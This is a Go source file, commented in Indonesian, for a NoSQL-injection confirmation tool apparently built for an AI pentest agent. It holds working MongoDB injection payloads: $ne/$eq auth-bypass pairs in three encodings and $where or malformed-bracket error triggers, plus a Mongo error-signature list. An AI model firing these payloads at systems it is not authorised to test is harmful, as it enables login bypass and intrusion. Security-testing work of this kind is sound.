package tools

// nosql_inject — konfirmasi NoSQL injection (operator MongoDB) + bukti
// diferensial bounded (T10).
//
// EKSPLOITASI NATIVE, BUKAN MCP (DESIGN/SECURITY.md §8, DESIGN/TOOLS.md §2):
//   - RiskLevel=high → gate manifest M-A: task diparkir pending_confirmation
//     sampai user menyetujui; model tidak bisa mem-bypass.
//   - Payload DAN struktur query dibangun tool dari korpus TETAP. Model
//     hanya memilih target, titik injeksi (nama param), dan subset teknik —
//     tidak ada jalur mengirim query arbitrer (bukan relay nosqlmap).
//   - Teknik 1 (auth_bypass): pasangan operator $ne/$eq dengan nilai acak
//     per run, tiga encoding tetap (query bracket, JSON-di-nilai, form
//     POST). Konfirmasi diferensial: TRUE ($ne = match-all) harus respons
//     normal yang berbeda dari FALSE ($eq = match-none); FALSE harus
//     berperilaku "tidak match" (error/kosong/lebih pendek/setara baseline);
//     hit diverifikasi ulang dengan pasangan acak KEDUA.
//   - Teknik 2 (error): payload $where + bracket $ne malformed → signature
//     error Mongo/mongoose bocor (status ≥400), absen di baseline, payload
//     mentah tidak ter-echo; verifikasi varian kedua.
//   - Query korpus READ-ONLY (semantik find/login): tanpa tulis, tanpa
//     $out/$merge, tanpa enumerasi menyeluruh — berhenti pada param pertama
//     yang terkonfirmasi.
//   - Cap request keras per target.

import (
	"context"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"path/filepath"
	"strings"
	"time"

	"agent1337/internal/registry"
)

// Batas runtime nosql_inject — keras, bukan saran.
const (
	// nosqlInjectMaxReqPerTarget: anggaran request per target. Batas ATAS
	// satu pass penuh TANPA konfirmasi (kasus terburuk: semua param, semua
	// encoding, semua payload dicoba):
	//
	//	baseline GET per param                        exploitMaxParams x 1 = 8
	//	baseline POST per param (lazy, encoding form) exploitMaxParams x 1 = 8
	//	auth_bypass: 3 encoding x pair (TRUE+FALSE)   exploitMaxParams x 6 = 48
	//	error: 2 payload per param                    exploitMaxParams x 2 = 16
	//	-------------------------------------------------------------------
	//	total                                                              = 80
	//
	// Verifikasi (pasangan/varian kedua) memakai sisa anggaran (≤16); bila
	// habis di tengah verifikasi, hit dihitung unverified_hits dengan catatan
	// jujur — tidak dipaksa. TestNoSQLInjectCapCoversFullPass menjaga angka
	// ini tetap sinkron dengan korpus.
	nosqlInjectMaxReqPerTarget = 96
)

// nosqlErrorSigs: signature bocoran error MongoDB/mongoose di body
// (dicocokkan case-insensitive). Wajib disertai status ≥400 dan absen di
// baseline — teks serupa di respons 200 lebih mungkin halaman debug yang
// meng-echo payload.
var nosqlErrorSigs = []string{
	"MongoError", "MongoServerError", "MongoParseError", "MongoInvalidArgumentError",
	"CastError", "BSONTypeError", "unknown operator", "unknown top level operator",
	"$where",
}

// nosqlEncoding satu varian encoding pasangan operator. build membuat
// key/value T (TRUE, $ne) dan F (FALSE, $eq) untuk canary tertentu;
// tokens = fragmen payload mentah untuk gerbang anti-echo (kemunculan yang
// tidak ada di baseline = respons meng-echo payload, bukan mengevaluasi).
type nosqlEncoding struct {
	label  string
	post   bool
	tokens []string
	build  func(param, canary string) (keyT, valT, keyF, valF string)
}

// nosqlEncodings tiga encoding TETAP (urutan tetap → deterministik).
func nosqlEncodings() []nosqlEncoding {
	bracket := []string{"[$ne]", "[$eq]", "%5B%24ne%5D", "%5B%24eq%5D"}
	jsonTok := []string{`{"$ne"`, `{"$eq"`, "%7B%22%24ne%22", "%7B%22%24eq%22"}
	return []nosqlEncoding{
		{label: "bracket-get", tokens: bracket, build: func(p, c string) (string, string, string, string) {
			return p + "[$ne]", c, p + "[$eq]", c
		}},
		{label: "json-value", tokens: jsonTok, build: func(p, c string) (string, string, string, string) {
			return p, `{"$ne":"` + c + `"}`, p, `{"$eq":"` + c + `"}`
		}},
		{label: "form-post", post: true, tokens: bracket, build: func(p, c string) (string, string, string, string) {
			return p + "[$ne]", c, p + "[$eq]", c
		}},
	}
}

// nosqlErrPayload satu payload pemicu error TETAP (read-only).
type nosqlErrPayload struct {
	label  string
	key    string
	value  string
	tokens []string
}

// nosqlErrPayloads dua varian tetap per param: operator $where dan bracket
// $ne yang tidak tertutup. Varian kedua dipakai sebagai verifikasi.
func nosqlErrPayloads(param string) []nosqlErrPayload {
	return []nosqlErrPayload{
		{label: "$where", key: param + "[$where]", value: "1",
			tokens: []string{"[$where]", "%5B%24where%5D"}},
		{label: "malformed-$ne", key: param + "[$ne", value: "1",
			tokens: []string{"[$ne", "%5B%24ne"}},
	}
}

// NoSQLInject membuat tool `nosql_inject`.
func NoSQLInject() *registry.Tool {
	return &registry.Tool{
		Name:     "nosql_inject",
		Version:  "1.0.0",
		Category: "web",
		Kind:     registry.KindScanner,
		// O-2: high → gateway memarkir task untuk persetujuan user.
		RiskLevel:   registry.RiskHigh,
		InputKind:   registry.InputNetwork,
		MitreID:     "T1190",
		MitreName:   "Exploit Public-Facing Application",
		ChainStates: []string{"confirmed"},
		MaxTargets:  exploitMaxTargets,
		Description: "Confirm NoSQL (MongoDB operator) injection on user-approved URLs with a fixed, tool-built payload corpus: an auth-bypass differential ($ne vs $eq with random values across bracket-query, JSON-value and form-POST encodings) and an error-based check ($where / malformed bracket with Mongo/mongoose error signatures). Hits are re-verified with a second independent random pair (or a second payload variant); responses echoing the raw payload are rejected; read-only, no arbitrary query relay, no writes; hard request cap per target. Requires user approval.",
		Params: []registry.Param{
			{Name: "targets", Type: registry.ParamURL, Required: true,
				Description: "Target URL(s), http(s)://host/path?param=value (user-defined targets only); may reference a previous task with task:<task_id>"},
			{Name: "params", Type: registry.ParamString, Default: "",
				Description: "Comma-separated injection points (query parameter names) to focus on; names not present in the URL are added as new query params. Default: every query param in the URL (max 8)"},
			{Name: "techniques", Type: registry.ParamString, Default: "",
				Description: "Comma-separated subset: auth_bypass,error. Default: both"},
			{Name: "timeout_ms", Type: registry.ParamInt, Default: int64(8000), Min: i64(500), Max: i64(30000),
				Description: "Per-request timeout in milliseconds"},
		},
		Run: runNoSQLInject,
	}
}

// nosqlBaseline: respons nilai jinak untuk satu param+encoding (pembanding
// diferensial + gerbang signature error). body disimpan untuk gerbang
// anti-echo (token yang sudah ada di baseline tidak bisa jadi bukti).
type nosqlBaseline struct {
	status int
	length int
	sig    bool
	body   string
}

// nosqlPair: respons TRUE ($ne) dan FALSE ($eq) satu encoding.
type nosqlPair struct {
	statusT, statusF int
	bodyT, bodyF     string
	urlF             string // URL FALSE (untuk row bukti)
}

// nosqlPoint: teknik yang terkonfirmasi pada satu param.
type nosqlPoint struct {
	param     string
	technique string
	encoding  string
	evidence  string
	url       string
}

// nosqlInjectResult satu baris artifact nosql_inject.jsonl.
type nosqlInjectResult struct {
	Target    string `json:"target"`
	Param     string `json:"param,omitempty"`
	Technique string `json:"technique,omitempty"`
	Encoding  string `json:"encoding,omitempty"`
	Evidence  string `json:"evidence,omitempty"`
	Requests  int    `json:"requests"`
	Note      string `json:"note,omitempty"`
}

type nosqlInjectOutcome struct {
	result   nosqlInjectResult
	rows     []registry.Row
	counters map[string]int64
	notes    []string
}

func runNoSQLInject(ctx context.Context, in registry.Input, ev registry.Emitter) (registry.Output, error) {
	urls := exploitTargets(in.Params, ev)
	if len(urls) == 0 {
		return registry.Output{}, fmt.Errorf("targets kosong")
	}
	want, err := exploitSubset(strParam(in.Params, "techniques", ""), []string{"auth_bypass", "error"})
	if err != nil {
		return registry.Output{}, err
	}
	focus := exploitFocusParams(strParam(in.Params, "params", ""))

	timeoutMs := intParam(in.Params, "timeout_ms", 8000)
	if timeoutMs < 500 {
		timeoutMs = 500
	}
	if timeoutMs > 30000 {
		timeoutMs = 30000
	}
	client := newExploitClient()
	client.h.Timeout = time.Duration(timeoutMs) * time.Millisecond

	counters := map[string]int64{}
	var results []nosqlInjectResult
	var samples []string
	for i, target := range urls {
		if err := ctx.Err(); err != nil {
			return registry.Output{}, fmt.Errorf("dibatalkan")
		}
		ev.Progress(int64(i), int64(len(urls)))
		oc := nosqlInjectOne(ctx, client, target, focus, want)
		for k, v := range oc.counters {
			counters[k] += v
			ev.Counter(k, v)
		}
		for _, r := range oc.rows {
			ev.Row(r)
		}
		results = append(results, oc.result)
		if oc.result.Technique != "" && len(samples) < 20 {
			samples = append(samples, fmt.Sprintf("confirmed nosql injection @ %s (param=%s teknik=%s encoding=%s)",
				oc.result.Target, oc.result.Param, oc.result.Technique, oc.result.Encoding))
		}
	}
	ev.Progress(1, 1)

	if len(samples) == 0 {
		samples = append(samples, "tidak ada injeksi NoSQL yang terkonfirmasi")
	}

	notes := []string{
		"Eksploitasi BOUNDED: korpus operator TETAP dibangun tool ($ne/$eq di bracket-get, json-value, form-post; error $where + bracket $ne malformed) — read-only, tanpa relay query dari model",
		fmt.Sprintf("cap keras %d request/target, %d target", nosqlInjectMaxReqPerTarget, exploitMaxTargets),
		"konfirmasi diferensial: baseline nilai jinak per param; TRUE ($ne nilai acak) harus respons normal yang beda, FALSE ($eq nilai acak) harus berperilaku \"tidak match\" (error/kosong/lebih pendek/setara baseline); hit diverifikasi pasangan acak KEDUA; respons yang meng-echo payload ditolak",
		"error-based: signature error Mongo/mongoose wajib muncul dengan status ≥400 DAN absen di baseline DAN payload tidak ter-echo; verifikasi varian kedua",
		"berhenti pada param pertama yang terkonfirmasi (bukan enumerasi menyeluruh)",
	}

	var artifacts []registry.ArtifactRef
	if in.Workdir != "" {
		path := filepath.Join(in.Workdir, "nosql_inject.jsonl")
		if err := writeJSONL(path, results); err != nil {
			ev.Log("warn", "gagal menulis nosql_inject.jsonl: "+err.Error())
		} else {
			artifacts = append(artifacts, exploitArtifactRef(in.Workdir, "nosql_inject.jsonl", len(results)))
		}
	}

	return registry.Output{
		Summary: registry.SummarySpec{
			Tool: "nosql_inject", Status: "ok",
			Counters: counters,
			Samples:  samples,
			Notes:    notes,
		},
		Artifacts: artifacts,
	}, nil
}

// nosqlInjectOne memproses satu target: baseline GET per param → teknik
// auth_bypass → teknik error. Deterministik: urutan param terurut, urutan
// teknik/encoding tetap.
func nosqlInjectOne(ctx context.Context, c *vulnClient, target string, focus []string, want map[string]bool) nosqlInjectOutcome {
	oc := nosqlInjectOutcome{counters: map[string]int64{}}
	oc.result = nosqlInjectResult{Target: target}
	used := 0
	finish := func() nosqlInjectOutcome {
		oc.result.Requests = used
		oc.result.Note = strings.Join(oc.notes, "; ")
		return oc
	}
	fail := func(msg string) nosqlInjectOutcome {
		oc.notes = append(oc.notes, msg)
		oc.counters["errors"]++
		oc.rows = append(oc.rows, registry.Row{Target: target, State: "error", Detail: sanitizeDetail(msg)})
		return finish()
	}

	params := exploitParamNames(target)
	if len(focus) > 0 {
		params = focus
	}
	if len(params) == 0 {
		oc.counters["skipped_no_params"]++
		oc.notes = append(oc.notes, "tidak ada query param di URL — sebutkan `params` untuk menargetkan nama param")
		return finish()
	}

	// Baseline GET per param: nilai jinak "1" — pembanding diferensial dan
	// gerbang signature error.
	baselines := map[string]nosqlBaseline{}
	postBaselines := map[string]nosqlBaseline{}
	exhausted := false
	failed := 0
	for _, p := range params {
		u := injectParam(target, p, "1")
		status, _, body, err := exploitFetch(ctx, c, u, &used, nosqlInjectMaxReqPerTarget)
		if errors.Is(err, errExploitBudget) {
			exhausted = true
			break
		}
		if err != nil {
			failed++
			continue
		}
		baselines[p] = nosqlBaseline{status: status, length: len(body), sig: nosqlSigPresent(body), body: body}
	}
	if len(baselines) == 0 {
		return fail("baseline tidak dapat diambil untuk semua param (target mati/timeout?)")
	}
	if failed > 0 {
		oc.counters["baseline_errors"] += int64(failed)
		oc.notes = append(oc.notes, fmt.Sprintf("%d dari %d baseline gagal diambil — param itu dilewati", failed, len(params)))
	}

	confirmed := false
	var point nosqlPoint
	if !exhausted && want["auth_bypass"] {
		point, confirmed, exhausted = nosqlTryAuth(ctx, c, target, params, baselines, postBaselines, &used, &oc)
	}
	if !exhausted && !confirmed && want["error"] {
		point, confirmed, exhausted = nosqlTryError(ctx, c, target, params, baselines, &used, &oc)
	}

	if exhausted {
		oc.notes = append(oc.notes, "anggaran request habis sebelum semua teknik selesai — cakupan terbatas")
	}
	if confirmed {
		oc.result.Param = point.param
		oc.result.Technique = point.technique
		oc.result.Encoding = point.encoding
		oc.result.Evidence = point.evidence
		oc.counters["confirmed"]++
		oc.counters["confirmed_"+point.technique]++
		oc.rows = append(oc.rows, registry.Row{
			Target: point.url, State: "confirmed",
			Detail: sanitizeDetail(fmt.Sprintf("NoSQL injection (%s) di param %q (%s) — %s", point.technique, point.param, point.encoding, point.evidence)),
			Extra:  extraJSON(map[string]any{"param": point.param, "technique": point.technique, "encoding": point.encoding, "evidence": point.evidence}),
		})
	}
	return finish()
}

// nosqlTryAuth: differential $ne vs $eq per param × encoding. Hit harus
// lolos verifikasi pasangan acak KEDUA (encoding sama).
func nosqlTryAuth(ctx context.Context, c *vulnClient, target string, params []string, baselines, postBaselines map[string]nosqlBaseline, used *int, oc *nosqlInjectOutcome) (nosqlPoint, bool, bool) {
	for _, p := range params {
		bl, ok := baselines[p]
		if !ok {
			continue
		}
		for _, enc := range nosqlEncodings() {
			// Baseline encoding form diambil lazily: respons POST bisa beda
			// status dari GET (mis. 405 vs 200 halaman form).
			ebl := bl
			if enc.post {
				pb, ok := postBaselines[p]
				if !ok {
					var err error
					pb, err = nosqlPostBaseline(ctx, c, target, p, used)
					if errors.Is(err, errExploitBudget) {
						return nosqlPoint{}, false, true
					}
					if err != nil {
						continue
					}
					postBaselines[p] = pb
				}
				ebl = pb
			}
			keyT, valT, keyF, valF := enc.build(p, exploitCanary())
			pair, err := nosqlPairFetch(ctx, c, target, enc.post, keyT, valT, keyF, valF, used)
			if errors.Is(err, errExploitBudget) {
				return nosqlPoint{}, false, true
			}
			if err != nil {
				continue
			}
			ev, hit := nosqlAuthHit(pair, ebl, enc.tokens)
			if !hit {
				continue
			}
			// Verifikasi: pasangan KEDUA dengan canary baru (independen).
			keyT2, valT2, keyF2, valF2 := enc.build(p, exploitCanary())
			pair2, err2 := nosqlPairFetch(ctx, c, target, enc.post, keyT2, valT2, keyF2, valF2, used)
			if errors.Is(err2, errExploitBudget) {
				oc.counters["unverified_hits"]++
				oc.notes = append(oc.notes, fmt.Sprintf("%s: verifikasi terpotong anggaran request — hit tidak dilaporkan", p))
				return nosqlPoint{}, false, true
			}
			if err2 != nil {
				oc.counters["unverified_hits"]++
				oc.notes = append(oc.notes, fmt.Sprintf("%s: hit pertama tidak bisa diverifikasi (pasangan kedua gagal)", p))
				continue
			}
			ev2, hit2 := nosqlAuthHit(pair2, ebl, enc.tokens)
			if !hit2 {
				oc.counters["unverified_hits"]++
				oc.notes = append(oc.notes, fmt.Sprintf("%s: hit pertama gugur verifikasi pasangan kedua — tidak dilaporkan", p))
				continue
			}
			return nosqlPoint{param: p, technique: "auth_bypass", encoding: enc.label,
				evidence: ev + "; verifikasi pasangan kedua: " + ev2, url: pair.urlF}, true, false
		}
	}
	return nosqlPoint{}, false, false
}

// nosqlTryError: payload $where / malformed per param; hit harus lolos
// verifikasi varian KEDUA (payload lain) pada param yang sama.
func nosqlTryError(ctx context.Context, c *vulnClient, target string, params []string, baselines map[string]nosqlBaseline, used *int, oc *nosqlInjectOutcome) (nosqlPoint, bool, bool) {
	for _, p := range params {
		bl, ok := baselines[p]
		if !ok {
			continue
		}
		if bl.sig {
			// Halaman param ini memang sudah memuat signature error →
			// tidak bisa diatribusikan ke payload; skip jujur.
			oc.counters["baseline_gated"]++
			continue
		}
		pls := nosqlErrPayloads(p)
		for i, pl := range pls {
			u := nosqlInjectGet(target, p, pl.key, pl.value)
			status, _, body, err := exploitFetch(ctx, c, u, used, nosqlInjectMaxReqPerTarget)
			if errors.Is(err, errExploitBudget) {
				return nosqlPoint{}, false, true
			}
			if err != nil {
				continue
			}
			ev, hit := nosqlErrHit(status, body, pl, bl)
			if !hit {
				continue
			}
			// Verifikasi: varian KEDUA (payload lain) harus ikut bocor.
			pl2 := pls[1-i]
			u2 := nosqlInjectGet(target, p, pl2.key, pl2.value)
			status2, _, body2, err2 := exploitFetch(ctx, c, u2, used, nosqlInjectMaxReqPerTarget)
			if errors.Is(err2, errExploitBudget) {
				oc.counters["unverified_hits"]++
				oc.notes = append(oc.notes, fmt.Sprintf("%s: verifikasi terpotong anggaran request — hit tidak dilaporkan", p))
				return nosqlPoint{}, false, true
			}
			if err2 != nil {
				oc.counters["unverified_hits"]++
				oc.notes = append(oc.notes, fmt.Sprintf("%s: hit pertama tidak bisa diverifikasi (varian kedua gagal)", p))
				continue
			}
			ev2, hit2 := nosqlErrHit(status2, body2, pl2, bl)
			if !hit2 {
				oc.counters["unverified_hits"]++
				oc.notes = append(oc.notes, fmt.Sprintf("%s: hit pertama gugur verifikasi varian kedua — tidak dilaporkan", p))
				continue
			}
			return nosqlPoint{param: p, technique: "error", encoding: "bracket-get",
				evidence: ev + "; verifikasi varian kedua: " + ev2, url: u}, true, false
		}
	}
	return nosqlPoint{}, false, false
}

// nosqlAuthHit: gerbang anti-echo + differential auth-bypass.
func nosqlAuthHit(pair nosqlPair, bl nosqlBaseline, tokens []string) (string, bool) {
	if exploitTokensReflected(pair.bodyT, tokens, bl.body) || exploitTokensReflected(pair.bodyF, tokens, bl.body) {
		return "", false
	}
	return nosqlAuthDifferential(pair, bl)
}

// nosqlAuthDifferential: evaluasi murni TRUE/FALSE (tanpa gate anti-echo).
//   - TRUE ($ne match-all) harus respons normal: status < 400. WAF yang
//     memblokir payload $ne (403) sementara $eq lolos BUKAN bukti injeksi.
//   - TRUE harus BEDA dari FALSE: status berbeda, atau panjang di luar
//     toleransi (exploitSimilarLen). Dua string literal acak pada app yang
//     tidak mem-parse operator menghasilkan respons identik → tolak.
//   - FALSE harus berperilaku "tidak match": error (≥400), kosong, lebih
//     pendek dari TRUE, atau setara baseline "tidak match". Template
//     seragam = false negative yang diterima (FP lebih mahal dari FN).
func nosqlAuthDifferential(pair nosqlPair, bl nosqlBaseline) (string, bool) {
	lenT, lenF := len(pair.bodyT), len(pair.bodyF)
	if pair.statusT >= 400 {
		return "", false
	}
	differ := pair.statusT != pair.statusF || !exploitSimilarLen(lenT, lenF)
	if !differ {
		return "", false
	}
	degraded := pair.statusF >= 400 || lenF == 0 || lenF < lenT || exploitSimilarLen(lenF, bl.length)
	if !degraded {
		return "", false
	}
	return fmt.Sprintf("differential: baseline=%d (%dB), TRUE($ne)=%d (%dB), FALSE($eq)=%d (%dB)",
		bl.status, bl.length, pair.statusT, lenT, pair.statusF, lenF), true
}

// nosqlErrHit: gerbang konfirmasi teknik error untuk satu respons.
func nosqlErrHit(status int, body string, pl nosqlErrPayload, bl nosqlBaseline) (string, bool) {
	if bl.sig {
		return "", false
	}
	if exploitTokensReflected(body, pl.tokens, bl.body) {
		return "", false
	}
	// Bocoran error DB nyaris selalu datang dengan status error; respons
	// 200 yang memuat teks serupa lebih mungkin halaman debug yang
	// meng-echo payload — tolak (FP lebih mahal dari FN).
	if status < 400 {
		return "", false
	}
	sig, ok := nosqlSigMatch(body)
	if !ok {
		return "", false
	}
	return fmt.Sprintf("signature error %q bocor (status %d, payload %s)", sig, status, pl.label), true
}

// nosqlSigPresent: ada signature error NoSQL di body (case-insensitive).
func nosqlSigPresent(body string) bool {
	_, ok := nosqlSigMatch(body)
	return ok
}

// nosqlSigMatch: signature error NoSQL pertama yang cocok di body.
func nosqlSigMatch(body string) (string, bool) {
	for _, sig := range nosqlErrorSigs {
		if exploitIndexFold(body, strings.ToLower(sig)) >= 0 {
			return sig, true
		}
	}
	return "", false
}

// nosqlPairFetch mengirim pasangan TRUE lalu FALSE untuk satu encoding,
// dihitung anggaran. errExploitBudget dikembalikan bila anggaran habis.
func nosqlPairFetch(ctx context.Context, c *vulnClient, target string, post bool, keyT, valT, keyF, valF string, used *int) (nosqlPair, error) {
	var p nosqlPair
	if post {
		st, body, err := nosqlPost(ctx, c, target, url.Values{keyT: {valT}}.Encode(), used)
		if err != nil {
			return p, err
		}
		p.statusT, p.bodyT = st, body
		sf, bodyF, err := nosqlPost(ctx, c, target, url.Values{keyF: {valF}}.Encode(), used)
		if err != nil {
			return p, err
		}
		p.statusF, p.bodyF, p.urlF = sf, bodyF, target
		return p, nil
	}
	uT := nosqlInjectGet(target, paramOfKey(keyT), keyT, valT)
	st, _, body, err := exploitFetch(ctx, c, uT, used, nosqlInjectMaxReqPerTarget)
	if err != nil {
		return p, err
	}
	p.statusT, p.bodyT = st, body
	uF := nosqlInjectGet(target, paramOfKey(keyF), keyF, valF)
	sf, _, bodyF, err := exploitFetch(ctx, c, uF, used, nosqlInjectMaxReqPerTarget)
	if err != nil {
		return p, err
	}
	p.statusF, p.bodyF, p.urlF = sf, bodyF, uF
	return p, nil
}

// paramOfKey: nama param asal dari key encoding — "user[$ne]" → "user",
// "user" → "user" (dipakai untuk menghapus param asli sebelum key operator
// dipasang; param asli yang tersisa bisa menutupi semantik operator).
func paramOfKey(key string) string {
	if i := strings.Index(key, "["); i >= 0 {
		return key[:i]
	}
	return key
}

// nosqlInjectGet mengganti param dengan key operator (bracket/JSON): param
// asli DIHAPUS bila key berubah, lalu key operator dipasang.
func nosqlInjectGet(rawurl, param, key, value string) string {
	u, err := url.Parse(rawurl)
	if err != nil {
		return rawurl
	}
	q := u.Query()
	if key != param {
		q.Del(param)
	}
	q.Set(key, value)
	u.RawQuery = q.Encode()
	return u.String()
}

// nosqlPostBaseline: baseline form POST (nilai jinak) — pembanding status
// dan gerbang anti-echo untuk encoding form.
func nosqlPostBaseline(ctx context.Context, c *vulnClient, target, param string, used *int) (nosqlBaseline, error) {
	status, body, err := nosqlPost(ctx, c, target, url.Values{param: {"1"}}.Encode(), used)
	if err != nil {
		return nosqlBaseline{}, err
	}
	return nosqlBaseline{status: status, length: len(body), sig: nosqlSigPresent(body), body: body}, nil
}

// nosqlPost satu POST form dengan hitungan anggaran; body dipotong
// webVulnMaxBody (sama seperti jalur GET).
func nosqlPost(ctx context.Context, c *vulnClient, rawurl, body string, used *int) (int, string, error) {
	if *used >= nosqlInjectMaxReqPerTarget {
		return 0, "", errExploitBudget
	}
	*used++
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, rawurl, strings.NewReader(body))
	if err != nil {
		return 0, "", err
	}
	ua := c.ua
	if ua == "" {
		ua = "Agent1337-vulnprobe/1.2"
	}
	req.Header.Set("User-Agent", ua)
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	resp, err := c.h.Do(req)
	if err != nil {
		return 0, "", err
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(io.LimitReader(resp.Body, webVulnMaxBody))
	return resp.StatusCode, string(b), nil
}
